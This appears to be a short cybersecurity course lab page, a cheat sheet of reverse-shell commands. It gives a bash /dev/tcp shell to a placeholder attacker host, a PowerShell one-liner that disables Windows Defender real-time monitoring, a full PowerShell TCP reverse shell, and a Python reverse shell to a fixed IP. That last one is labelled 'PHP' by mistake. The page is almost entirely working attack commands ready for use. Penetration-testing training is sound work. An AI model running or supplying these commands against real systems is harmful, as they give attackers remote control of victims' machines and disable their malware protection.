Bash Reverse Shell
------------------

-   Command: `/bin/bash -i >& /dev/tcp/AttackerIP/PORT 0>&1`
-   To test this, open a port on your Kali (attacker) machine using the following command: `nc -nvl -p 4449`
-   Once the port is open, you can run the first command on the attacked machine,
***
 and then you will have a reverse shell

Disable Windows Defender through PowerShell
--------------------------------------------------------------------------------------------------------------------------------------------------------

-   `Set-MpPreference -DisableRealTimeMonitoring $true`

Windows Reverse Shell
------------------------------------------------------------------------------------------------------------

-   Once Defender is disabled, run, run cmd.exe in a PowerShell window to be able to run the following: `powershell -c "$client = New-Object System.Net.Sockets.TCPClient('ATTACKERIP',ATTACKERPORT); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"`

-   Remember to change the 'ATTACKERIP' and 'ATTACKERPORT' in the code above before executing

PHP Reverse Shell
----------------------------------------------------------------------------------------------------

-   `python3 -c 'import socket; from subprocess import run; from os import dup2;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.5.58",4444)); dup2(s.fileno(),0); dup2(s.fileno(),1); dup2(s.fileno(),2);run(["/bin/bash","-i"]);' [Source](https://www.linuxfordevices.com/tutorials/shell-script/reverse-shell-in-python)`

## Reflections
***
-   [Reflection on the Reverse Shell Lab](https://github.com/Paiet/SEC-335/wiki/Reflection-on-the-Reverse-Shell-Lab)